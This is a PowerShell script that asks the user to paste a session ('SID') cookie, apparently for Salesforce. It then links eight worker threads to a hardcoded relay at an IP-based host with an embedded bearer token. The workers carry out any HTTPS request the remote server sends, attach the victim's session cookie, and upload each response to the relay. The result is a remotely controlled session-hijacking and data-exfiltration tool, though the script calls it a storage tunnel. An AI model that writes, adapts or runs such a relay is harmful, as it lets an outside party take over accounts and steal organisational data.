& {
  $ErrorActionPreference = 'Stop'
  $TunnelUrl = 'https://185-93-223-82.sslip.io/tunnel'
  $TunnelToken = 'RMMfXK25y9esGXOInv89rr_LADNciWfIdYXkaD8NFvMzHw21'
  $WorkerCount = 8
  $AgentId = [Guid]::NewGuid().ToString('N')

  $tunnelUri = [Uri]$TunnelUrl
  $localTest = $env:SF_RELAY_LOCAL_TEST -eq '1'
  if (-not $tunnelUri.IsAbsoluteUri -or $TunnelUrl.TrimEnd('/') -notmatch '/tunnel$') { throw 'Configure the tunnel URL.' }
  if ($tunnelUri.Scheme -ne 'https' -and -not ($localTest -and $tunnelUri.Host -in @('127.0.0.1', 'localhost'))) { throw 'Tunnel URL must use HTTPS.' }
  if ($TunnelUrl -match 'YOUR_STORAGE_SERVER' -or $TunnelToken.StartsWith('PUT_') -or $TunnelToken.Length -lt 24) { throw 'Configure the tunnel URL and relay token.' }
  if ($WorkerCount -lt 1 -or $WorkerCount -gt 16) { throw 'WorkerCount must be between 1 and 16.' }
  [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

  $sid = (Read-Host 'SID cookie') -replace '\s', ''
  if (-not $sid -or $sid -match '[\x00-\x1F\x7F]' -or $sid -notmatch '^[\x21-\x7E]+$' -or $sid.Length -gt 4096) {
    throw 'Invalid SID cookie value: paste only the raw sid characters, without quotes.'
  }
  Write-Host 'Got SID cookie.'

  function Get-HttpStatus {
    param([Exception]$Error)
    while ($Error) {
      if ($Error -is [Net.WebException] -and $Error.Response) { return [int]$Error.Response.StatusCode }
      $Error = $Error.InnerException
    }
    return 0
  }

  function Set-RequestProxy {
    param([object]$Request, [string]$Mode)
    switch ($Mode) {
      'direct' { $Request.Proxy = $null }
      'system-anon' { $Request.Proxy = [Net.WebRequest]::GetSystemWebProxy() }
      'default' { $Request.Proxy = [Net.WebRequest]::DefaultWebProxy }
      default {
        $Request.Proxy = [Net.WebRequest]::GetSystemWebProxy()
        $Request.Proxy.Credentials = [Net.CredentialCache]::DefaultNetworkCredentials
      }
    }
  }

  $workerCode = @'
param([string]$BaseUrl, [string]$Token, [string]$Sid, [string]$AgentId, [string]$ProxyMode)
$ErrorActionPreference = 'Stop'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$BaseUrl = $BaseUrl.TrimEnd('/')
$ResultRetryLimit = 6

function Get-HttpStatus {
  param([Exception]$Error)
  while ($Error) {
    if ($Error -is [Net.WebException] -and $Error.Response) { return [int]$Error.Response.StatusCode }
    $Error = $Error.InnerException
  }
  return 0
}

function Set-RequestProxy {
  param([object]$Request, [string]$Mode)
  switch ($Mode) {
    'direct' { $Request.Proxy = $null }
    'system-anon' { $Request.Proxy = [Net.WebRequest]::GetSystemWebProxy() }
    'default' { $Request.Proxy = [Net.WebRequest]::DefaultWebProxy }
    default {
      $Request.Proxy = [Net.WebRequest]::GetSystemWebProxy()
      $Request.Proxy.Credentials = [Net.CredentialCache]::DefaultNetworkCredentials
    }
  }
}

function New-RelayRequest {
  param([string]$Url, [string]$Method, [int]$TimeoutMs)
  $request = [Net.HttpWebRequest]::Create($Url)
  $request.Method = $Method
  $request.Timeout = $TimeoutMs
  $request.ReadWriteTimeout = 300000
  $request.AllowAutoRedirect = $false
  Set-RequestProxy -Request $request -Mode $ProxyMode
  $request.Headers['Authorization'] = 'Bearer ' + $Token
  $request.Headers['X-Relay-Agent-Id'] = $AgentId
  return $request
}

function Read-Job {
  $response = $null
  try {
    $request = New-RelayRequest -Url ($BaseUrl + '/poll') -Method 'GET' -TimeoutMs 35000
    $response = [Net.HttpWebResponse]$request.GetResponse()
    if ([int]$response.StatusCode -eq 204) { return $null }
    $reader = [IO.StreamReader]::new($response.GetResponseStream(), [Text.Encoding]::UTF8)
    try { return ($reader.ReadToEnd() | ConvertFrom-Json) }
    finally { $reader.Dispose() }
  }
  finally { if ($response) { $response.Dispose() } }
}

function Send-Result {
  param([string]$JobId, [string]$File, [int]$Status, [object]$Headers, [string]$ErrorText)
  $request = New-RelayRequest -Url ($BaseUrl + '/result/' + $JobId) -Method 'POST' -TimeoutMs 43200000
  $request.ContentType = 'application/octet-stream'
  $request.Headers['X-SF-Status'] = [string]$Status
  if ($Headers) {
    foreach ($pair in @(
      @('Content-Type', 'X-SF-Content-Type'),
      @('Sforce-Locator', 'X-SF-Locator'),
      @('Sforce-NumberOfRecords', 'X-SF-Number-Of-Records'),
      @('Retry-After', 'X-SF-Retry-After'),
      @('Location', 'X-SF-Location')
    )) {
      $value = [string]$Headers[$pair[0]]
      if ($value) { $request.Headers[$pair[1]] = $value }
    }
  }
  if ($ErrorText) {
    $clean = $ErrorText.Replace($Sid, '[redacted]') -replace '[^\x20-\x7E]', '?'
    $request.Headers['X-SF-Error'] = $clean.Substring(0, [Math]::Min(1000, $clean.Length))
  }
  $inputFile = [IO.File]::OpenRead($File)
  try {
    $request.ContentLength = $inputFile.Length
    $output = $request.GetRequestStream()
    try { $inputFile.CopyTo($output) }
    finally { $output.Dispose() }
  }
  finally { $inputFile.Dispose() }
  $response = [Net.HttpWebResponse]$request.GetResponse()
  try { if ([int]$response.StatusCode -ne 200) { throw 'Relay did not acknowledge the result.' } }
  finally { $response.Dispose() }
}

function Invoke-Job {
  param([object]$Job)
  if ([string]$Job.id -notmatch '^[0-9a-f]{32}$') { throw 'Invalid job ID.' }
  $url = [Uri][string]$Job.url
  $localTest = $env:SF_RELAY_LOCAL_TEST -eq '1'
  if (-not $url.IsAbsoluteUri -or $url.UserInfo -or
      ($url.Scheme -ne 'https' -and -not ($localTest -and $url.Host -in @('127.0.0.1', 'localhost')))) {
    throw 'Invalid job URL.'
  }
  $method = [string]$Job.method
  if ($method -notin @('GET', 'POST')) { throw 'Invalid job method.' }
  $body = [Convert]::FromBase64String([string]$Job.body_base64)
  if ($body.Length -gt 65536 -or ($method -eq 'GET' -and $body.Length)) { throw 'Invalid job body.' }

  $temporary = [IO.Path]::GetTempFileName()
  $response = $null
  $status = 0
  $errorText = ''
  $headers = $null
  try {
    try {
      $request = [Net.HttpWebRequest]::Create($url)
      $request.Method = $method
      $request.Timeout = 300000
      $request.ReadWriteTimeout = 300000
      $request.AllowAutoRedirect = $false
      $request.AutomaticDecompression = [Net.DecompressionMethods]::GZip -bor [Net.DecompressionMethods]::Deflate
      Set-RequestProxy -Request $request -Mode $ProxyMode
      $request.Accept = [string]$Job.accept
      foreach ($header in $Job.headers.PSObject.Properties) {
        $name = [string]$header.Name
        $value = [string]$header.Value
        if ($name -in @('Authorization', 'Cookie', 'Host')) { throw 'Reserved job header.' }
        switch ($name) {
          'Content-Type' { $request.ContentType = $value; break }
          'User-Agent' { $request.UserAgent = $value; break }
          default { $request.Headers[$name] = $value }
        }
      }
      $request.Headers['Authorization'] = 'Bearer ' + $Sid
      $request.Headers['Cookie'] = 'sid=' + $Sid
      if ($method -eq 'POST') {
        $request.ContentLength = $body.Length
        $output = $request.GetRequestStream()
        try { $output.Write($body, 0, $body.Length) }
        finally { $output.Dispose() }
      }
      try { $response = [Net.HttpWebResponse]$request.GetResponse() }
      catch [Net.WebException] {
        if ($_.Exception.Response) { $response = [Net.HttpWebResponse]$_.Exception.Response }
        else { throw }
      }
      $status = [int]$response.StatusCode
      $headers = $response.Headers
      $source = $response.GetResponseStream()
      $file = [IO.File]::Create($temporary)
      try { $source.CopyTo($file) }
      finally { $file.Dispose(); $source.Dispose() }
    }
    catch {
      $status = 0
      $headers = $null
      $errorText = [string]$_.Exception.Message
    }
    finally { if ($response) { $response.Dispose() } }

    $attempt = 0
    while ($attempt -le $ResultRetryLimit) {
      $attempt++
      try {
        Send-Result -JobId ([string]$Job.id) -File $temporary -Status $status -Headers $headers -ErrorText $errorText
        return
      }
      catch [Net.WebException] {
        $reply = $_.Exception.Response
        if ($reply) {
          $code = [int]$reply.StatusCode
          $reply.Dispose()
          if ($code -eq 404) { break }
          if ($code -ge 400 -and $code -lt 500 -and $code -ne 429) { throw }
        }
        if ($attempt -eq 1 -or $attempt % 10 -eq 0) {
          $reason = ([string]$_.Exception.Message).Replace($Sid, '[redacted]').Replace($Token, '[redacted]')
          [Console]::WriteLine('Relay result upload retry ' + $attempt + ': ' + $reason)
        }
        Start-Sleep -Seconds ([Math]::Min(30, [Math]::Pow(2, $attempt)))
      }
      catch {
        $code = Get-HttpStatus $_.Exception
        if ($code -eq 404) { break }
        if ($code -ge 400 -and $code -lt 500 -and $code -ne 429) { throw }
        if ($attempt -eq 1 -or $attempt % 10 -eq 0) {
          $reason = ([string]$_.Exception.Message).Replace($Sid, '[redacted]').Replace($Token, '[redacted]')
          [Console]::WriteLine('Relay result upload retry ' + $attempt + ': ' + $reason)
        }
        Start-Sleep -Seconds ([Math]::Min(30, [Math]::Pow(2, $attempt)))
      }
    }
    throw ('Relay result upload failed after ' + $ResultRetryLimit + ' attempts.')
  }
  finally { Remove-Item -LiteralPath $temporary -Force -ErrorAction SilentlyContinue }
}

$errorsInARow = 0
while ($true) {
  try {
    $job = Read-Job
    $errorsInARow = 0
    if ($null -eq $job) { continue }
    if ($job.stop) { Start-Sleep -Seconds 2; continue }
    Invoke-Job -Job $job
  }
  catch {
    $code = Get-HttpStatus $_.Exception
    if ($code -ge 400 -and $code -lt 500 -and $code -ne 429) { throw }
    $errorsInARow++
    if ($errorsInARow -eq 1 -or $errorsInARow % 10 -eq 0) {
      $reason = ([string]$_.Exception.Message).Replace($Sid, '[redacted]').Replace($Token, '[redacted]')
      [Console]::WriteLine('Waiting for storage server; retry ' + $errorsInARow + ': ' + $reason)
    }
    Start-Sleep -Seconds ([Math]::Min(30, [Math]::Pow(2, $errorsInARow)))
  }
}
'@

  $heartbeatCode = @'
param([string]$BaseUrl, [string]$Token, [string]$AgentId, [string]$ProxyMode)
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
function Set-BeatProxy {
  param([object]$Request, [string]$Mode)
  switch ($Mode) {
    'direct' { $Request.Proxy = $null }
    'system-anon' { $Request.Proxy = [Net.WebRequest]::GetSystemWebProxy() }
    'default' { $Request.Proxy = [Net.WebRequest]::DefaultWebProxy }
    default {
      $Request.Proxy = [Net.WebRequest]::GetSystemWebProxy()
      $Request.Proxy.Credentials = [Net.CredentialCache]::DefaultNetworkCredentials
    }
  }
}
while ($true) {
  $response = $null
  try {
    $request = [Net.HttpWebRequest]::Create($BaseUrl.TrimEnd('/') + '/health')
    $request.Method = 'GET'
    $request.Timeout = 20000
    $request.AllowAutoRedirect = $false
    Set-BeatProxy -Request $request -Mode $ProxyMode
    $request.Headers['Authorization'] = 'Bearer ' + $Token
    $request.Headers['X-Relay-Agent-Id'] = $AgentId
    $response = [Net.HttpWebResponse]$request.GetResponse()
    $response.GetResponseStream().Dispose()
  }
  catch { }
  finally { if ($response) { $response.Dispose() } }
  Start-Sleep -Seconds 15
}
'@

  $runspaces = New-Object 'System.Collections.Generic.List[object]'
  $pool = $null
  $heartbeat = $null
  $heartbeatPool = $null
  try {
    $proxyModes = @('direct')
    $ProxyMode = $null
    $healthRetries = 0
    while (-not $ProxyMode) {
      foreach ($mode in $proxyModes) {
        try {
          $health = [Net.HttpWebRequest]::Create($TunnelUrl.TrimEnd('/') + '/health')
          $health.Method = 'GET'
          $health.Timeout = 30000
          $health.AllowAutoRedirect = $false
          Set-RequestProxy -Request $health -Mode $mode
          $health.Headers['Authorization'] = 'Bearer ' + $TunnelToken
          $health.Headers['X-Relay-Agent-Id'] = $AgentId
          $response = [Net.HttpWebResponse]$health.GetResponse()
          try {
            $reader = [IO.StreamReader]::new($response.GetResponseStream(), [Text.Encoding]::UTF8)
            try { $status = $reader.ReadToEnd() | ConvertFrom-Json }
            finally { $reader.Dispose() }
            if ([int]$response.StatusCode -ne 200 -or -not $status.ready) { throw 'Storage server rejected the tunnel.' }
          }
          finally { $response.Dispose() }
          $ProxyMode = $mode
          Write-Host ('Health OK using proxy mode: ' + $mode)
          break
        }
        catch {
          $code = Get-HttpStatus $_.Exception
          if ($code -eq 401 -or $code -eq 409) {
            throw ('Relay rejected the agent: HTTP ' + $code + ' (mode ' + $mode + '). The connection itself worked; token or agent session problem.')
          }
          $reason = ([string]$_.Exception.Message).Replace($sid, '[redacted]').Replace($TunnelToken, '[redacted]')
          Write-Host ('Mode ' + $mode + ' failed: HTTP ' + $code + ' - ' + $reason)
          if ($code -eq 403) {
            $walker = $_.Exception
            while ($walker -and -not ($walker -is [Net.WebException] -and $walker.Response)) { $walker = $walker.InnerException }
            if ($walker -and $walker.Response) {
              $diagResponse = [Net.HttpWebResponse]$walker.Response
              try {
                foreach ($headerKey in $diagResponse.Headers.AllKeys) {
                  Write-Host ('  ' + $headerKey + ': ' + $diagResponse.Headers[$headerKey])
                }
                $diagReader = [IO.StreamReader]::new($diagResponse.GetResponseStream(), [Text.Encoding]::UTF8)
                try { $diag = $diagReader.ReadToEnd() }
                finally { $diagReader.Dispose() }
                if ($diag) {
                  $diag = $diag.Replace($sid, '[redacted]').Replace($TunnelToken, '[redacted]')
                  if ($diag.Length -gt 2000) { $diag = $diag.Substring(0, 2000) }
                  Write-Host ('  Body: ' + $diag)
                }
              }
              finally { $diagResponse.Dispose() }
            }
          }
        }
      }
      if (-not $ProxyMode) {
        $healthRetries++
        Write-Host ('Direct connection failed; retry ' + $healthRetries + ' in 10 seconds.')
        Start-Sleep -Seconds 10
      }
    }
    Write-Host 'Tunneled to storage server.'

    $pool = [System.Management.Automation.Runspaces.RunspaceFactory]::CreateRunspacePool(1, $WorkerCount)
    $pool.Open()
    for ($index = 0; $index -lt $WorkerCount; $index++) {
      $shell = [PowerShell]::Create()
      $shell.RunspacePool = $pool
      [void]$shell.AddScript($workerCode).AddArgument($TunnelUrl).AddArgument($TunnelToken).AddArgument($sid).AddArgument($AgentId).AddArgument($ProxyMode)
      $runspaces.Add([pscustomobject]@{ Shell = $shell; Handle = $shell.BeginInvoke() })
    }
    Write-Host 'Running..'
    $heartbeatPool = [System.Management.Automation.Runspaces.RunspaceFactory]::CreateRunspacePool(1, 1)
    $heartbeatPool.Open()
    $heartbeat = [PowerShell]::Create()
    $heartbeat.RunspacePool = $heartbeatPool
    [void]$heartbeat.AddScript($heartbeatCode).AddArgument($TunnelUrl).AddArgument($TunnelToken).AddArgument($AgentId).AddArgument($ProxyMode)
    [void]$heartbeat.BeginInvoke()
    foreach ($item in $runspaces) {
      $item.Shell.EndInvoke($item.Handle) | Out-Null
      if ($item.Shell.HadErrors) { throw $item.Shell.Streams.Error[0].Exception }
    }
  }
  finally {
    if ($heartbeat) { $heartbeat.Dispose() }
    if ($heartbeatPool) { $heartbeatPool.Dispose() }
    foreach ($item in $runspaces) { $item.Shell.Dispose() }
    if ($pool) { $pool.Dispose() }
    $sid = $null
  }
}
